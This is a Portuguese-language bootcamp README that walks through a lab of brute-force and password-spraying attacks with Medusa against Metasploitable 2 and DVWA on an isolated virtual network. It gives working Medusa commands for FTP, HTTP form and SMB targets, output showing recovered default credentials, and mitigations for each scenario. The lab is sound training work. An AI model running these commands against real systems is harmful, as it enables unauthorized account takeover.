# Laboratório de Força Bruta com Medusa — Kali Linux + Metasploitable 2

Projeto prático desenvolvido durante o bootcamp de Cybersecurity, com o objetivo de simular ataques de força bruta em diferentes serviços (FTP, aplicação web via DVWA e SMB) usando a ferramenta **Medusa**, em um ambiente controlado e isolado.

> ⚠️ **Aviso:** Este projeto foi realizado exclusivamente em ambiente de laboratório, isolado da internet e de redes de produção, com máquinas virtuais propositalmente vulneráveis (Metasploitable 2) criadas para fins educacionais. Técnicas de força bruta nunca devem ser aplicadas contra sistemas sem autorização explícita.

## Objetivos

- Compreender o funcionamento de ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado.
- Documentar o processo técnico de forma clara e reprodutível.
- Reconhecer vulnerabilidades comuns associadas a políticas fracas de senha e propor mitigações.

## Ambiente utilizado

Diferente do sugerido originalmente (VirtualBox), o laboratório foi montado com **QEMU/KVM via virt-manager**, usando uma rede virtual isolada (`lab`, `10.10.10.0/24`) para simular a rede host-only pedida no desafio.

| Item                   | Detalhe                                                                 |
| ---------------------- | ----------------------------------------------------------------------- |
| Hipervisor             | QEMU/KVM (virt-manager)                                                 |
| Máquina atacante       | Kali Linux                                                              |
| Máquina alvo           | Metasploitable 2                                                        |
| Rede                   | Rede virtual isolada (`lab`), modo _Isolated_, sub-rede `10.10.10.0/24` |
| IP do Metasploitable 2 | `10.10.10.247`                                                          |

### Reconhecimento inicial

Antes dos ataques, foi feito o levantamento básico do ambiente:

1. Identificação do IP de cada máquina na rede `lab` com `ip a` (Kali e Metasploitable).
2. Teste de conectividade entre as VMs:
   ```bash
   ping -c 4 10.10.10.247
   ```
3. Varredura de portas/serviços com Nmap para confirmar os serviços ativos no alvo (FTP, HTTP, SMB, entre outros):
   ```bash
   nmap -sV 10.10.10.247
   ```

Evidência: `images/01-ip-a.png`, `images/02-ping.png`, `images/03-nmap-scan.png`

## Ferramenta principal

**Medusa** — ferramenta de força bruta paralelizada, utilizada para testar múltiplas credenciais contra serviços de rede (FTP, HTTP, SMB, entre outros).

## Wordlists

As wordlists utilizadas estão na pasta [`/wordlists`](./wordlists):

- `users.txt` — usuários testados nos ataques de FTP e HTTP
- `pass.txt` — senhas testadas nos ataques de FTP e HTTP
- `smb_users.txt` — usuários testados no ataque de SMB
- `senhas_spray.txt` — pequeno conjunto de senhas comuns usado no password spraying de SMB

---

## Cenário 1 — Força bruta em FTP

### Teste manual (antes do ataque)

Antes de automatizar, foi feita uma tentativa manual de login no FTP do Metasploitable com credenciais inválidas, para confirmar o comportamento do serviço em caso de erro:

```bash
ftp 10.10.10.247
# Login com usuário/senha aleatórios → "530 Login incorrect."
```

### Comando do ataque

```bash
medusa -h 10.10.10.247 -U users.txt -P pass.txt -M ftp -t 6
```

### Resultado

O Medusa testou as combinações das wordlists e encontrou a credencial válida:

```
2026-12-19 16:53:31 ACCOUNT FOUND: [ftp] Host: 10.10.10.247 User: msfadmin Password: msfadmin [SUCCESS]
```

Evidência: `images/04-ftp-bruteforce.png`

### Validação

Login manual repetido com a credencial encontrada, confirmando o acesso:

```bash
ftp 10.10.10.247
# Name: msfadmin / Password: msfadmin
# 230 Login successful.
```

Evidência: `images/05-ftp-login-success.png`

### Mitigação

- Desativar login anônimo/FTP quando não necessário.
- Impor política de senha forte e bloqueio de conta após N tentativas falhas.
- Preferir SFTP/FTPS em vez de FTP puro (que trafega credenciais sem criptografia).
- Implementar fail2ban ou equivalente para limitar tentativas de login por IP.

---

## Cenário 2 — Automação de tentativas em formulário web (DVWA)

### Reconhecimento do formulário

Foi acessado `http://10.10.10.247/dvwa/login.php` pelo navegador do Kali. Um login de teste com dados inválidos foi enviado e, pelo painel de desenvolvedor (DevTools → aba Network), observou-se que os dados do formulário (`username` e `password`) trafegam **em texto claro** na requisição POST, sem nenhuma proteção adicional (ex: token CSRF, rate limiting visível).

Evidência: `images/06-dvwa-devtools-request.png`

### Comando do ataque

```bash
medusa -h 10.10.10.247 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

### Resultado

2026-12-19 17:23:39 ACCOUNT FOUND: [http] Host: 10.10.10.247 User: admin Password: password [SUCCESS]

Evidência: `images/07-dvwa-bruteforce.png`

### Validação

Login manual no formulário do DVWA com a credencial encontrada, confirmando o acesso ao painel.

Evidência: `images/08-dvwa-login-success.png`

### Mitigação

- Implementar CAPTCHA após múltiplas tentativas falhas.
- Bloqueio temporário de conta/IP após N tentativas.
- Autenticação multifator (MFA).
- Uso de HTTPS para que, mesmo que o formulário seja atacado, as credenciais não trafeguem em texto claro na rede.
- Monitoramento e alertas de tentativas repetidas de login (WAF/IDS).

---

## Cenário 3 — Password spraying em SMB

### Comando do ataque

```bash
medusa -h 10.10.10.247 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Aqui a lógica é inversa à força bruta tradicional: em vez de testar muitas senhas contra um usuário, testa-se um conjunto pequeno de senhas comuns (`senhas_spray.txt`) contra vários usuários (`smb_users.txt`), reduzindo o risco de bloqueio de conta por excesso de tentativas — o que caracteriza o _password spraying_.

### Resultado

```
ACCOUNT FOUND: [smbnt] Host: 10.10.10.247 User: msfadmin Password: msfadmin [SUCCESS]
```

Evidência: `images/09-smb-bruteforce.png`

### Validação

Primeiro, tentativa com senha incorreta para confirmar o comportamento de falha:

```bash
smbclient -L //10.10.10.247 -U msfadmin
# senha incorreta → acesso negado
```

Evidência: `images/10-smbclient-fail.png`

Em seguida, acesso com a credencial encontrada pelo Medusa, confirmando o sucesso:

```bash
smbclient -L //10.10.10.247 -U msfadmin
# senha correta → listagem de compartilhamentos
```

Evidência: `images/11-smbclient-success.png`

### Mitigação

- Política de bloqueio sensível a password spraying (detectar padrão de poucas senhas testadas em muitas contas, não apenas múltiplas tentativas no mesmo usuário).
- Eliminar senhas padrão/fracas e proibir reutilização entre contas.
- Desativar SMBv1 e protocolos legados.
- Monitoramento de autenticações SMB malsucedidas (SIEM) e alertas de spraying.

---

## Conclusões

Este laboratório demonstrou, na prática, como credenciais fracas e padrão (`msfadmin:msfadmin`) tornam serviços como FTP, HTTP e SMB vulneráveis a ataques automatizados simples. Mesmo com ferramentas básicas como o Medusa e wordlists pequenas, foi possível comprometer os três serviços testados no Metasploitable 2.

O maior aprendizado técnico foi perceber a diferença entre força bruta tradicional (muitas senhas, um usuário) e password spraying (poucas senhas, muitos usuários), além de observar como a ausência de criptografia (FTP e HTTP sem TLS) expõe credenciais mesmo sem um ataque bem-sucedido, apenas interceptando o tráfego.

_(Opcional: comente aqui as dificuldades técnicas que você teve, como configurar a rede isolada no virt-manager ou ajustar o firewall do host — mostra profundidade além do roteiro.)_

## Referências

- [Medusa — GitHub](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [DVWA](https://github.com/digininja/DVWA)
